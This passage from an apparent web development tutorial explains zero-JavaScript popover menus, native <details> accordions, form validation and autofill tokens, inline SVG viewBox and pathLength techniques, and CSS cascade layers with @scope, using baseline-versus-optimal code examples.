2. Zero-JavaScript Light-Dismiss User Menu Inside an `overflow: hidden` Table Row (`popover`)

```text
Scenario: Inside a data table row clipped by `overflow: hidden`, each row has a `"•••"` actions trigger opening a menu that must:
  1. Escape the container's `overflow: hidden` without JS portals.
  2. Auto-close when clicking anywhere outside, pressing `Escape`, or opening another row's `"•••"` menu.
```

#### 1. Baseline: `position: absolute` Menu Inside `overflow: hidden` Card **Clipped Off at Card Border**

An absolute child inside an `overflow: hidden` parent is sliced off at the parent's border box.

```html
<div class="row-clipped">
    <span>invoice-2026-12.pdf</span>
    <div class="dropdown-clipped">Download / Archive / Delete</div>
</div>
<!-- Defect: Bottom 80px of .dropdown-clipped is sliced off by .row-clipped { overflow: hidden }! -->
```

```css
.row-clipped {
    position: relative;
    overflow: hidden;
}
.dropdown-clipped {
    position: absolute;
    top: 100%;
    right: 0;
}
```

#### 2. Optimal: Declarative `popovertarget` + `popover="auto"` **Escapes Clip + Zero-JS Light Dismiss**

`popover="auto"` teleports the menu into the Top Layer (escaping `overflow: hidden`), closes any previously open row menu automatically, and handles `Escape` + outside-click light dismiss with zero JavaScript!

```html
<div class="row-clipped">
    <span>invoice-2026-12.pdf</span>
    <button type="button" popovertarget="row-1-menu" aria-label="Invoice actions">&bull;&bull;&bull;</button>

    <div id="row-1-menu" class="action-popover" popover="auto">
        <button type="button">Download PDF</button>
        <button type="button">Archive</button>
    </div>
</div>
<!-- Zero lines of JavaScript: renders in Top Layer above all clips, auto-dismisses on outside click or Escape! -->
```

```css
.action-popover:popover-open {
    display: grid;
    gap: 4px;
    padding: 6px;
    border: 1px solid #28303a;
    border-radius: 8px;
    background: #171c22;
    box-shadow: 0 12px 28px rgb(0 0 0 / 0.5);
}
```

3. Exclusive Zero-JS FAQ Accordion That Reveals Automatically on Browser `Ctrl+F` (`<details name="...">`)

```text
Scenario: Build a 3-item FAQ accordion where opening one question automatically closes any currently open question, keyboard `Enter`/`Space` works natively, and browser Find-in-Page (`Cmd/Ctrl + F`) expands hidden answers automatically when matching text sits inside.
```

#### 1. Baseline: Custom JS Accordion With `display: none` Answer Panels **Breaks `Ctrl+F` Find-in-Page**

Custom `display: none` panels hide text from browser `Cmd/Ctrl + F` search (unless `hidden="until-found"` + `beforematch` JS is wired manually) and require JS state handlers for exclusive toggling.

```html
<div class="faq-js-only">
    <div class="faq-q">How does regional failover work?</div>
    <div class="faq-a" style="display: none">DNS health checks shift traffic in 15 seconds.</div>
</div>
<!-- Pressing Cmd+F for "15 seconds" finds 0 matches on page! -->
```

```css
.faq-a {
    display: none;
}
```

#### 2. Optimal: Native `<details name="arch-faq">` + `<summary>` **Zero JS + Exclusive + Auto `Ctrl+F` Reveal**

Sharing `name="arch-faq"` across sibling `<details>` turns them into an exclusive radio-like accordion group natively, and browsers auto-open `<details>` whenever Find-in-Page matches text inside!

```html
<div class="faq-group">
    <details name="arch-faq" open>
        <summary>How does regional failover work?</summary>
        <p>Route53 health checks drain unhealthy regions and shift traffic within 15 seconds.</p>
    </details>
    <details name="arch-faq">
        <summary>Are backups encrypted at rest?</summary>
        <p>Every snapshot uses envelope encryption with customer-managed KMS keys.</p>
    </details>
    <details name="arch-faq">
        <summary>What is the RPO guarantee?</summary>
        <p>Synchronous WAL replication guarantees zero committed-transaction data loss (RPO = 0).</p>
    </details>
</div>
<!-- Opening item 2 automatically closes item 1; Cmd+F for "RPO = 0" auto-opens item 3! -->
```

```css
.faq-group details {
    border-bottom: 1px solid #28303a;
    padding-block: 10px;
}

.faq-group summary {
    font-weight: 600;
    cursor: pointer;
    padding-block: 4px;
}

.faq-group summary:focus-visible {
    outline: 2px solid #2dd4bf;
    outline-offset: 2px;
    border-radius: 4px;
}
```

---

<a id="21-advanced-forms-and-validation-lifecycle"></a>

## 21. Advanced Forms: `ValidityState`, `:user-invalid`, `autocomplete` & Security

### Theory

- **Constraint API Object** `input.validity` <!-- great -->
- **Passkey / Password Manager Hook** `autocomplete="webauthn"` <!-- great -->
- **`setCustomValidity("")`** `Clears Error! (Non-Empty = Fail)` <!-- ok -->
- **Client Validation Security?** `UX Only — Always Verify Server!` <!-- bad -->

Production forms demand precise field-level error summaries without clunky external validation frameworks, seamless password-manager and passkey autofill, double-submit prevention, and clear HTTP/CSRF security boundaries.

1. **The Native Constraint Validation Lifecycle (`ValidityState`):**
   - Every form control maintains a live `element.validity` (`ValidityState`) object exposing boolean flags: `valueMissing` (`required`), `typeMismatch` (`type="email" | "url"`), `patternMismatch` (`pattern`), `tooShort` / `tooLong` (`minlength`/`maxlength`), `rangeUnderflow` / `rangeOverflow` (`min`/`max`), `stepMismatch` (`step`), `badInput`, `customError`, and overall `valid`.
   - **`setCustomValidity(message)` Trap:** Passing **any non-empty string** marks the input invalid (`validity.customError === true`). To mark the field valid again (for example, once `"Confirm Password"` matches `"Password"`), you **must call `setCustomValidity("")` with an empty string** — forgetting to clear it locks the form unsubmittable forever!
   - **Custom Accessible Error UI (`novalidate` + `checkValidity()` + `aria-invalid`):** Browser native speech-bubble popups disappear after a few seconds and cannot be styled. Adding `novalidate` on `<form>` suppresses native popups while keeping `form.checkValidity()` and `:user-invalid` active so your `submit` handler can render persistent inline `<p id="err-email">` messages linked via `aria-describedby` + `aria-invalid="true"` and move focus to the first invalid input!
2. **Autofill & Passkey Token Precision (`autocomplete`):**
   - Password managers and OS passkeys rely on exact WHATWG `autocomplete` tokens: `username`, `current-password`, `new-password` (triggers strong password generator on signup/reset!), `one-time-code`, `cc-number`, `cc-exp`, `shipping street-address`, and `username webauthn` (conditional passkey autofill prompt!).
3. **Form Security & Submission Semantics:**
   - **GET vs POST:** Never use `method="get"` for passwords, tokens, or state mutations — GET serializes values into the URL query string (leaking secrets into browser history, server access logs, and `Referer` headers) and violates HTTP idempotency!
   - **`formnovalidate` on "Save Draft":** A secondary `<button type="submit" formnovalidate formaction="/drafts">Save Draft</button>` bypasses `required` validation cleanly while the primary Submit button still enforces full constraints.

```text
Example 1: Custom Accessible Validation Flow on Submit

User clicks [Submit] on <form novalidate>
  │
  ├── form.checkValidity() === true  --> Disable submit button (`aria-disabled="true"`), send request
  │
  └── form.checkValidity() === false --> event.preventDefault()
        1. Map each invalid field's `el.validity` flags -> human message in `#err-<id>`
        2. Set `aria-invalid="true"` + `aria-describedby="err-<id>"`
        3. Call `firstInvalidEl.focus()` so keyboard & screen-reader users land right on Error #1!
```

> **Analogy** 🛂
>
> **Picture it — airport pre-check kiosk vs border officer**
>
> Client-side HTML/JS validation is the friendly touchscreen kiosk before the queue that warns *"You forgot to sign line 4"* in zero milliseconds so you don't wait 20 minutes for nothing. Server-side validation is the border officer inside the booth — anyone with `curl` can walk straight around the kiosk, so the officer **never** trusts the kiosk stamp alone.

> **Interactive animation:** `t21-validity-lifecycle`

```javascript
// Pure ValidityState inspector mapping native flags to deterministic status
function checkValidityState(value, rules) {
    const state = {
        valueMissing: Boolean(rules.required && value === ""),
        typeMismatch: Boolean(rules.type === "email" && value !== "" && !/^[^@\s]+@[^@\s]+\.[^@\s]+$/.test(value)),
        tooShort: Boolean(rules.minLength && value !== "" && value.length < rules.minLength),
        patternMismatch: Boolean(rules.pattern && value !== "" && !new RegExp(`^${rules.pattern}$`).test(value)),
        customError: Boolean(rules.customError),
    };
    state.valid = !Object.values(state).some(Boolean);
    return state;
}

console.log(JSON.stringify(checkValidityState("abc", { required: true, minLength: 8, pattern: "[a-z0-9-]+" })));
// {"valueMissing":false,"typeMismatch":false,"tooShort":true,"patternMismatch":false,"customError":false,"valid":false}
```

- **Strength — `formdata` event & `new FormData(form, submitter)` capture multi-button forms cleanly.** Passing the second `submitter` argument to `new FormData(form, e.submitter)` includes the clicked submit button's `name=value` pair automatically!
- **Weakness — `disabled` on a submitting button drops focus!** Instead of setting `button.disabled = true` mid-flight (which drops keyboard focus to `<body>`), set `aria-disabled="true"` and guard double-clicks in your submit handler so focus remains anchored on the button!

> **Warning**
>
> Never trust `maxlength`, `pattern`, `required`, or `accept=".png"` for security! Every HTML attribute can be deleted in DevTools or bypassed with a single `fetch()` / `curl` call — enforce schema validation, authentication, and CSRF verification on the server.

### Questions

1. Fix the `setCustomValidity` Permanent-Lockout Bug in a Password-Confirmation Form

```text
Scenario: On a signup form (`new-password`), a developer validates matching passwords by calling `confirmInput.setCustomValidity("Passwords do not match")` on mismatch, but forgets to reset it when the user fixes the typo!
Result: Even when both fields match identically, `form.checkValidity()` returns `false` forever! Write the complete password + passkey-friendly markup and pure validation logic.
```

#### 1. Baseline: Uncleared `setCustomValidity()` + Wrong `autocomplete` **Form Permanently Locked Invalid**

Once `setCustomValidity("...")` sets a non-empty string, `validity.customError` stays `true` on every subsequent keystroke until `setCustomValidity("")` is called!

```html
<form>
    <input id="pw1" type="password" name="password" />
    <input id="pw2" type="password" name="confirm" />
    <button type="submit">Create Account</button>
</form>
<!-- Defect 1: missing autocomplete="new-password" blocks password-manager generator -->
<!-- Defect 2: once mismatch fires, form can NEVER submit even after passwords match! -->
```

```javascript
function validateConfirmBug(pw, confirm, currentCustomError) {
    let customError = currentCustomError;
    if (pw !== confirm) customError = "Passwords must match";
    // BUG: forgot `else customError = ""`!
    return { valid: customError === "", customError };
}
console.log(JSON.stringify(validateConfirmBug("correct-horse-99", "correct-horse-99", "Passwords must match")));
// {"valid":false,"customError":"Passwords must match"}
```

#### 2. Optimal: Always Reset `setCustomValidity("")` on Match + `autocomplete="new-password"` **Clean Recovery + Generator Hook**

Compute the error string (`pw === confirm ? "" : "Passwords must match"`) and pass it unconditionally to `setCustomValidity(msg)` on `input` events for *both* password fields!

```html
<form id="signup-form" novalidate>
    <div class="field">
        <label for="email">Work email</label>
        <input id="email" name="email" type="email" autocomplete="username" required />
    </div>
    <div class="field">
        <label for="pw">New password (12+ characters)</label>
        <input id="pw" name="password" type="password" autocomplete="new-password" minlength="12" required />
    </div>
    <div class="field">
        <label for="pw-confirm">Confirm new password</label>
        <input id="pw-confirm" name="confirm" type="password" autocomplete="new-password" aria-describedby="pw-err" required />
        <p id="pw-err" class="error-text" aria-live="polite"></p>
    </div>
    <button type="submit">Create Account</button>
</form>
```

```css
.field input[aria-invalid="true"],
.field input:user-invalid {
    border-color: #f48771;
}

.error-text {
    color: #f48771;
    font-size: 0.875rem;
}
```

```javascript
function syncConfirmValidity(pw, confirm) {
    // Passing "" clears validity.customError immediately when strings match!
    const customError = confirm.length > 0 && pw !== confirm ? "Passwords must match." : "";
    return { valid: pw.length >= 12 && pw === confirm && customError === "", customError };
}

console.log(JSON.stringify(syncConfirmValidity("correct-horse-99", "wrong")));
// {"valid":false,"customError":"Passwords must match."}
console.log(JSON.stringify(syncConfirmValidity("correct-horse-99", "correct-horse-99")));
// {"valid":true,"customError":""}
```

> **Interactive animation:** `q21-custom-validity`

2. Multi-Action Form With `"Save Draft"` Bypassing Validation (`formnovalidate`) and `"Publish"` Enforcing It

```text
Scenario: A CMS article editor has required fields (`title`, `slug`, `summary`). Clicking `"Publish"` must validate every required field; clicking `"Save Draft"` inside the SAME `<form>` must submit partial unfinished work to `/articles/draft` without failing validation or needing JavaScript hacks.
```

#### 1. Baseline: Two Separate Forms or JS-Cloned Hidden Inputs **Duplicated State Bug**

Duplicating inputs across two forms or toggling `required` attributes on click in JS invites race conditions.

```html
<form action="/articles/publish" method="post">
    <input name="title" required />
    <!-- Bug: plain submit button blocked when title is empty! -->
    <button type="submit">Save Draft</button>
    <button type="submit">Publish</button>
</form>
```

```css
form {
    display: grid;
    gap: 12px;
}
```

#### 2. Optimal: Native Submitter Overrides (`formnovalidate` + `formaction`) **Zero-JS Dual Workflow**

HTML5 submit buttons support per-button `formnovalidate`, `formaction`, `formmethod`, and `formenctype` overrides directly on the clicked `<button type="submit">`!

```html
<form action="/articles/publish" method="post">
    <label for="post-title">Article title</label>
    <input id="post-title" name="title" type="text" required />

    <div class="editor-actions">
        <button type="submit" name="intent" value="draft" formaction="/articles/draft" formnovalidate>
            Save Draft
        </button>
        <button type="submit" name="intent" value="publish">
            Publish Article
        </button>
    </div>
</form>
<!-- Clicking "Save Draft" POSTs partial fields to /articles/draft with intent=draft, skipping required checks! -->
<!-- Clicking "Publish Article" enforces required checks and POSTs to /articles/publish with intent=publish! -->
```

```css
.editor-actions {
    display: flex;
    gap: 10px;
}
```

3. Double-Submit Prevention Without Dropping Keyboard Focus (`aria-disabled` vs `disabled`)

```text
Scenario: When a user presses `Enter` on `"Pay $49.00"`, setting `btn.disabled = true` prevents double-charging — BUT immediately blurs the button, dropping screen-reader & keyboard focus to `document.body`!
Keep focus anchored on the submitting button while blocking duplicate submissions.
```

#### 1. Baseline: `button.disabled = true` Mid-Flight **Focus Drops to `<body>`**

Browsers cannot keep focus on a `disabled` element, immediately ejecting `document.activeElement`.

```html
<button id="pay-btn-bug" type="submit" disabled>Processing...</button>
<!-- activeElement ejected to document.body the instant disabled=true is set! -->
```

```css
button:disabled {
    opacity: 0.5;
}
```

#### 2. Optimal: `aria-disabled="true"` + In-Flight Guard **Blocks Double Submit + Retains Focus**

Keep the button focusable, set `aria-disabled="true"` + `data-busy="true"`, announce busy state, and short-circuit duplicate `submit` events!

```html
<button id="pay-btn" class="pay-btn" type="submit" aria-disabled="true" data-busy="true">
    Processing payment&hellip;
</button>
<!-- Keyboard focus remains on #pay-btn; screen reader announces dimmed/unavailable state; 2nd Enter ignored -->
```

```css
.pay-btn[aria-disabled="true"] {
    opacity: 0.65;
    cursor: not-allowed;
}
```

```javascript
function tryBeginSubmit(buttonState) {
    if (buttonState.ariaDisabled === "true") {
        return { allowNetworkCall: false, nextState: buttonState };
    }
    return {
        allowNetworkCall: true,
        nextState: { ariaDisabled: "true", label: "Processing payment..." },
    };
}

const s1 = tryBeginSubmit({ ariaDisabled: "false", label: "Pay $49.00" });
const s2 = tryBeginSubmit(s1.nextState);
console.log(s1.allowNetworkCall, s2.allowNetworkCall); // true false
```

---

<a id="22-inline-svg-viewbox-and-styling"></a>

## 22. Inline SVG Architecture, `viewBox` Coordinates & Vector Styling

### Theory

- **Coordinate Window** `viewBox="minX minY W H"` <!-- great -->
- **Theme-Adaptive Icon** `stroke="currentColor"` <!-- great -->
- **Uniform Stroke Under Scale** `vector-effect: non-scaling-stroke` <!-- good -->
- **Duplicate `<linearGradient id>`** `Collides Document-Wide!` <!-- bad -->

**Inline SVG** (`<svg>` embedded directly in HTML rather than loaded via `<img src="icon.svg">`) lives inside the **same DOM and CSS cascade** as your HTML elements — meaning CSS `:hover`, custom properties (`var(--accent)`), `currentColor`, transitions, and `@keyframes` can style and animate individual `<path>`, `<circle>`, and `<rect>` sub-nodes at infinite Retina sharpness.

1. **Viewport (`width`, `height`) vs `viewBox="minX minY width height"`:**
   - `width="48" height="48"` defines the outer **CSS pixel frame** on the web page.
   - `viewBox="0 0 24 24"` defines the internal **virtual camera coordinate system**: a coordinate at `(12, 12)` renders at `(24px, 24px)` on screen (`2×` zoom). Shifting to `viewBox="-12 -12 24 24"` puts `(0, 0)` dead-center in the frame so radial rings and clock hands rotate cleanly around the origin!
   - **`preserveAspectRatio` (default `xMidYMid meet`):** When outer CSS aspect ratio differs from `viewBox` aspect ratio, `meet` letterboxes the graphic cleanly inside the frame (like `object-fit: contain`), `slice` crops to fill (like `object-fit: cover`), and `none` stretches non-uniformly (useful for full-width section dividers).
2. **Path Drawing Animations (`stroke-dasharray` + `stroke-dashoffset` + `pathLength="100"`):**
   - Normally, animating a check-mark or progress ring requires computing `2 * π * r` (or calling `path.getTotalLength()` in JS).
   - Adding HTML attribute **`pathLength="100"`** on *any* `<circle>` or `<path>` normalizes its total perimeter to **`100` user units** in pure markup! Then `stroke-dasharray: 100; stroke-dashoffset: calc(100 - var(--progress));` animates `0% → 100%` path drawing with **zero JavaScript math**!
3. **Sprite Reuse (`<symbol>` + `<use href="#icon-id">`) & ID Collision Hazard:**
   - Define shared icons once inside `<svg hidden><symbol id="ico-check" viewBox="0 0 24 24">…</symbol></svg>` and stamp instances via `<svg width="20" height="20" aria-hidden="true"><use href="#ico-check" /></svg>` (which instantiates an encapsulated Shadow-DOM clone inheriting `currentColor` and custom properties!).
   - **Critical gotcha:** Inline SVG `<defs>` IDs (`<linearGradient id="glow">`, `<clipPath id="mask">`) share the **global HTML document ID namespace**! If Component A renders `<linearGradient id="grad">` and hides inside a `display: none` tab, Component B referencing `fill="url(#grad)"` goes **completely invisible/black** because `url(#grad)` resolves to the first hidden DOM node! Always prefix or scope SVG `<defs>` IDs uniquely per component/icon!

```text
Example 1: `viewBox="-50 -50 100 100"` Centered Coordinate Space Mapped Into a `200×200px` CSS Box

  (-50, -50) top-left                         (50, -50) top-right
       +-----------------------------------------+
       |                    |                    |
       |              (0, 0) center!             |  --> <circle cx="0" cy="0" r="40" pathLength="100" />
       |                    |                    |      maps cleanly to (100px, 100px) with r = 80px!
       +-----------------------------------------+
  (-50,  50) bottom-left                      (50,  50) bottom-right
```

> **Analogy** 🎥
>
> **Picture it — stadium Jumbotron & camera zoom**
>
> `width` and `height` on `<svg>` are the physical dimensions of the **TV screen on your living-room wall**. `viewBox="minX minY W H"` is **where the camera operator aims and zooms the lens** over the football field: shrinking `viewBox` from `0 0 100 100` down to `25 25 50 50` zooms `2×` closer onto midfield without changing the size of your TV on the wall by a single millimeter.

> **Interactive animation:** `t22-svg-viewbox-dash`

```javascript
// Exact SVG viewBox -> CSS viewport pixel projection & classic circumference dashoffset math
function svgViewBoxMap(pt, vbMin, vbSize, cssViewportPx) {
    return ((pt - vbMin) / vbSize) * cssViewportPx;
}

function ringDashOffset(radius, progressPct) {
    const circumference = 2 * Math.PI * radius;
    return {
        circumference: Number(circumference.toFixed(2)),
        dashoffset: Number((circumference * (1 - progressPct / 100)).toFixed(2)),
    };
}

// Point x=50 inside viewBox="-100 0 200 100" rendered in a 400px wide <svg>:
console.log(svgViewBoxMap(50, -100, 200, 400)); // 300
// r=40 circle at 75% progress (or simply use pathLength="100" -> dashoffset = 25!):
console.log(JSON.stringify(ringDashOffset(40, 75))); // {"circumference":251.33,"dashoffset":62.83}
```

- **Strength — `pathLength="100"` makes arbitrary curved paths trivially animatable in pure CSS.** No `getTotalLength()` layout read required on mount.
- **Weakness — Inline SVG `transform-origin: center` behaves differently from HTML unless `transform-box: fill-box` is set!** By default, SVG transforms measure relative to the `0, 0` SVG canvas origin (`view-box`), causing rotated sub-shapes to swing wildly in a wide arc unless you add `transform-box: fill-box; transform-origin: center;`.

> **Tip**
>
> When stretching an SVG chart or wireframe container non-uniformly (`preserveAspectRatio="none"`), add **`vector-effect="non-scaling-stroke"`** to your `<path>` elements so a `1.5px` line stays crisp `1.5px` everywhere instead of warping into `6px` wide vertical strokes and `0.5px` thin horizontal strokes!

### Questions

1. Pure-CSS Animated Gauge / Sparkline Path Using `pathLength="100"` (Zero JS `getTotalLength()`)

```text
Scenario: Animate a curved telemetry latency line drawing itself smoothly from `0%` to `100%` and drive a circular health meter to `82%` purely via CSS `--score: 82`, without running client JS to measure `path.getTotalLength()`.
```

#### 1. Baseline: Hardcoded Pixel `stroke-dasharray` Guessing **Over-Draws or Under-Draws Curve**

Guessing `stroke-dasharray: 250` on a cubic Bézier curve leaves an ugly gap or finishes early at `70%` of the animation duration.

```html
<svg width="80" height="80" viewBox="0 0 100 100">
    <!-- Guessing 250 instead of 2*pi*40 = 251.33 skews percentage accuracy -->
    <circle class="meter-guess" cx="50" cy="50" r="40" fill="none" stroke="#2dd4bf" stroke-width="8" />
</svg>
```

```css
.meter-guess {
    stroke-dasharray: 250;
    stroke-dashoffset: 45;
}
```

#### 2. Optimal: `pathLength="100"` Normalized Perimeter + `--score` Custom Property **Exact 0–100 Math on Any Shape**

`pathLength="100"` normalizes any circle, polygon, or Bézier spline to exact `0..100` percentage units!

```html
<svg
    class="health-gauge"
    width="80"
    height="80"
    viewBox="-50 -50 100 100"
    role="img"
    aria-label="Service health score: 82%"
    style="--score: 82">
    <!-- Background track centered at (0,0) -->
    <circle cx="0" cy="0" r="40" fill="none" stroke="#1e293b" stroke-width="8" />
    <!-- Active arc normalized to 100 units via pathLength="100" -->
    <circle
        class="gauge-arc"
        cx="0"
        cy="0"
        r="40"
        pathLength="100"
        fill="none"
        stroke="currentColor"
        stroke-width="8"
        stroke-linecap="round" />
    <text x="0" y="5" text-anchor="middle" fill="#f8fafc" font-size="20" font-weight="700">82%</text>
</svg>
<!-- Computed dashoffset: 100 - 82 = 18 -> sweeps exact 82% of circumference from 12 o'clock (-90deg)! -->
```

```css
.health-gauge {
    --score: 0;
    color: #2dd4bf;
}

.gauge-arc {
    transform: rotate(-90deg); /* Start sweep at 12 o'clock around (0,0) center */
    stroke-dasharray: 100;
    stroke-dashoffset: calc(100 - var(--score));
    transition: stroke-dashoffset 450ms cubic-bezier(0.22, 1, 0.36, 1);
}
```

> **Interactive animation:** `q22-svg-pathlength`

2. Fix Disappearing Gradient Icons Caused by Duplicate Inline SVG `<defs>` IDs + `display: none` Tabs

```text
Scenario: Two dashboard widgets inline the same designer-exported SVG containing `<linearGradient id="a">` and `fill="url(#a)"`. Widget 1 sits inside a collapsed `display: none` mobile drawer; Widget 2 sits visible on the main header.
Mystery bug: On mobile, Widget 2's icon disappears completely! Explain the exact DOM `url(#a)` resolution failure and fix it.
```

#### 1. Baseline: Unprefixed Exported `id="a"` Duplicated Across Components **Icon Vanishes When Sibling Hides**

`url(#a)` queries the **first** `#a` in the global HTML document — which lives inside the `display: none` drawer and therefore computes zero paint geometry!

```html
<!-- Hidden mobile drawer appears earlier in DOM with generic id="a" -->
<div style="display: none">
    <svg viewBox="0 0 24 24"><defs><linearGradient id="a"><stop stop-color="#2dd4bf"/></linearGradient></defs><circle cx="12" cy="12" r="10" fill="url(#a)"/></svg>
</div>

<!-- Visible desktop header icon resolves url(#a) to the hidden node above -> RENDERS BLANK! -->
<header>
    <svg viewBox="0 0 24 24"><defs><linearGradient id="a"><stop stop-color="#2dd4bf"/></linearGradient></defs><circle cx="12" cy="12" r="10" fill="url(#a)"/></svg>
</header>
```

```css
header svg {
    inline-size: 24px;
    block-size: 24px;
}
```

#### 2. Optimal: Top-Level Shared `<svg style="width:0;height:0;position:absolute">` Sprite (Not `display: none`!) or Scoped Unique IDs **Always Renders**

Never put shared SVG `<defs>` inside a `display: none` container! Either namespace gradient IDs uniquely per instance (`id="brand-logo-grad-header"`) or host shared `<defs>` + `<symbol>` once inside a `0×0` visually off-flow `<svg aria-hidden="true">` (using `width="0" height="0"`, NOT `display: none`, so gradients remain paintable!).

```html
<!-- Shared sprite & gradient defs: 0x0 positioned (NOT display: none!) so url(#tt-brand-grad) always paints -->
<svg aria-hidden="true" width="0" height="0" style="position: absolute; overflow: hidden">
    <defs>
        <linearGradient id="tt-brand-grad" x1="0" y1="0" x2="1" y2="1">
            <stop offset="0%" stop-color="#2dd4bf" />
            <stop offset="100%" stop-color="#38bdf8" />
        </linearGradient>
        <symbol id="ico-orb" viewBox="0 0 24 24">
            <circle cx="12" cy="12" r="10" fill="url(#tt-brand-grad)" />
        </symbol>
    </defs>
</svg>

<header>
    <svg width="24" height="24" aria-hidden="true"><use href="#ico-orb" /></svg>
</header>
<!-- Both mobile and desktop instances reference #ico-orb and paint #tt-brand-grad reliably -->
```

```css
header svg {
    display: block;
}
```

3. Fix Wobbling Off-Center Rotation on an SVG Gear Sub-Group (`transform-box: fill-box`)

```text
Scenario: Inside a `240x120` architecture diagram `<svg viewBox="0 0 240 120">`, a gear `<g class="gear">` sits at `(180, 60)`. Applying `.gear { transform: rotate(45deg); transform-origin: center; }` flings the gear off-canvas instead of spinning it in place around `(180, 60)`! Fix the CSS transform reference box.
```

#### 1. Baseline: Default SVG `transform-box: view-box` **Rotates Around `(120, 60)` Canvas Center!**

In CSS Transforms on SVG children, `transform-origin: center` defaults to `50% 50%` of the **entire SVG `viewBox`** (`120, 60`), not the `<g>` element's own bounding box!

```html
<svg width="240" height="120" viewBox="0 0 240 120">
    <g class="gear-bug"><circle cx="180" cy="60" r="18" /></g>
</svg>
```

```css
.gear-bug {
    transform-origin: center; /* Orbits wildly around (120, 60) instead of (180, 60)! */
    transform: rotate(45deg);
}
```

#### 2. Optimal: `transform-box: fill-box` + `transform-origin: center` **Spins Around Element's Own Center**

`transform-box: fill-box` switches `transform-origin` percentages to measure the `<g>`/`<path>` element's own tight object bounding box (`180, 60`)!

```html
<svg width="240" height="120" viewBox="0 0 240 120">
    <g class="gear-clean"><circle cx="180" cy="60" r="18" stroke="#2dd4bf" stroke-dasharray="6 4" fill="none" /></g>
</svg>
<!-- Spins smoothly in place around (180, 60) -->
```

```css
.gear-clean {
    transform-box: fill-box; /* Anchors 50% 50% to this element's own bounding box! */
    transform-origin: center;
    animation: gear-spin 6s linear infinite;
}

@keyframes gear-spin {
    to {
        transform: rotate(360deg);
    }
}
```

---

<a id="unit-5"></a>

## Unit 5 — Modern Cascade, Relational Selectors & Layout Engine Internals

How `@layer`, `@scope`, `:has()`, formatting contexts, stacking contexts, intrinsic sizing, `subgrid`, `@container` queries, and CSS Anchor Positioning solve architecture and layout problems that once demanded JavaScript.

---

<a id="23-cascade-layers-and-scope"></a>

## 23. Cascade Layers (`@layer`), `@scope` & Zero-Specificity Architecture

### Theory

- **Upfront Layer Contract** `@layer reset, base, components, utilities;` <!-- great -->
- **Unlayered Normal CSS** `Beats EVERY Normal @layer!` <!-- ok -->
- **`!important` in `@layer`** `INVERTS Layer Precedence!` <!-- ok -->
- **Donut Scope Syntax** `@scope (.card) to (.slot)` <!-- great -->

In large teams and third-party vendor integrations, specificity `(A, B, C)` is the wrong tool for architectural precedence: a single `.vendor-datepicker #cal td.day` `(1, 2, 1)` defeats your `.bg-brand` `(0, 1, 0)` utility simply because the vendor chained an ID. **Cascade Layers (`@layer`)** solve this permanently by adding an explicit architectural precedence step **above specificity**!

1. **How `@layer` Precedence Works:**
   - Declare your entire layer stack on line 1 of your entry stylesheet: **`@layer reset, tokens, base, vendor, components, utilities;`**.
   - For **normal (non-`!important`) declarations**, a later layer **always beats** an earlier layer regardless of specificity! `.hidden { display: none; }` `(0, 1, 0)` inside `@layer utilities` effortlessly beats `#nav ul li a.item { display: inline-block; }` `(1, 1, 4)` inside `@layer vendor`!
   - **Crucial Rule 1 — Unlayered styles win over ALL normal layers:** Any CSS rule written *outside* `@layer` sits in an implicit highest normal bucket above every named layer (allowing gradual migration, or surprising you if you forget to wrap legacy global resets in `@layer reset`!). You can pull entire third-party CSS files directly into a low-priority layer via `@import url("vendor.css") layer(vendor);`.
   - **Crucial Rule 2 — `!important` INVERTS layer order:** Just as User `!important` beats Author `!important`, an **`!important` declaration in an EARLIER layer (`@layer reset`) beats `!important` in a LATER layer (`@layer utilities`)**! Reserve `!important` inside early layers strictly for non-negotiable accessibility invariants (like `[hidden] { display: none !important; }`).
2. **`@scope` & Donut Scoping (`@scope (<root>) to (<limit>)`):**
   - Classic descendant selectors (`.panel .title`) bleed infinitely deep into nested child components (a `.card` nested inside `.panel` accidentally inherits `.panel .title`!).
   - **`@scope (.panel) to (.slot-content)`** creates a **donut scope**: styles apply inside `.panel` *up to* `.slot-content`, stopping cleanly at the inner boundary! Furthermore, `@scope` introduces **DOM Proximity** into the cascade (right between Specificity and Source Order): when two `@scope` blocks tie on specificity, the **closer ancestor in the DOM** wins (solving light-inside-dark-inside-light nested theme cards without `!important`!).

```text
Example 1: Complete Modern Author Cascade Precedence (Top Wins!)

  1. @layer reset      { ... !important }   <-- HIGHEST (!important INVERTS layer order!)
  2. @layer components { ... !important }
  3. @layer utilities  { ... !important }
  4. Unlayered         { ... !important }
  -----------------------------------------
  5. Inline style="..." (normal)
  6. Unlayered normal CSS                   <-- Beats every normal @layer!
  7. @layer utilities  (normal)             <-- (0,1,0) here beats (1,9,9) in components!
  8. @layer components (normal)
  9. @layer vendor     (normal)
 10. @layer reset      (normal)             <-- LOWEST author priority
  (Specificity -> @scope Proximity -> Source Order ONLY break ties WITHIN the same layer!)
```

> **Analogy** 🏢
>
> **Picture it — courthouse floors vs loudness**
>
> Specificity `(A, B, C)` is how loudly two lawyers shout in the **same courtroom**. `@layer` is the **court hierarchy** (*District Court → Appeals Court → Supreme Court*): a calm whisper (`(0, 1, 0)`) from the Supreme Court (`@layer utilities`) overrules a megaphone (`(1, 5, 3)`) from District Court (`@layer vendor`) every single time.

> **Interactive animation:** `t23-cascade-layers`

```javascript
// Exact CSS Cascade Layer + !important inversion + Specificity tie-breaker
function pickCascadeLayerWinner(rules, layerOrder) {
    const rank = (r) => {
        const idx = r.layer ? layerOrder.indexOf(r.layer) : layerOrder.length; // unlayered > all normal layers
        return r.important ? 1000 + (layerOrder.length - idx) : idx; // !important inverts layer order!
    };
    return [...rules].sort((a, b) => {
        if (a.important !== b.important) return a.important ? -1 : 1;
        if (rank(a) !== rank(b)) return rank(b) - rank(a);
        for (let i = 0; i < 3; i++) if (a.spec[i] !== b.spec[i]) return b.spec[i] - a.spec[i];
        return b.order - a.order;
    })[0].name;
}

const layers = ["reset", "base", "components", "utilities"];
console.log(
    pickCascadeLayerWinner(
        [
            { name: "components #hero .btn", layer: "components", spec: [1, 1, 0], important: false, order: 1 },
            { name: "utilities .hidden", layer: "utilities", spec: [0, 1, 0], important: false, order: 2 },
        ],
        layers
    )
); // utilities .hidden

console.log(
    pickCascadeLayerWinner(
        [
            { name: "reset !important", layer: "reset", spec: [0, 0, 1], important: true, order: 1 },
            { name: "utilities !important", layer: "utilities", spec: [0, 1, 0], important: true, order: 2 },
        ],
        layers
    )
); // reset !important
```

- **Strength — Tames third-party CSS permanently without `!important`.** Wrapping external widget stylesheets inside `@layer vendor` guarantees your `@layer components` and `@layer utilities` always win cleanly.
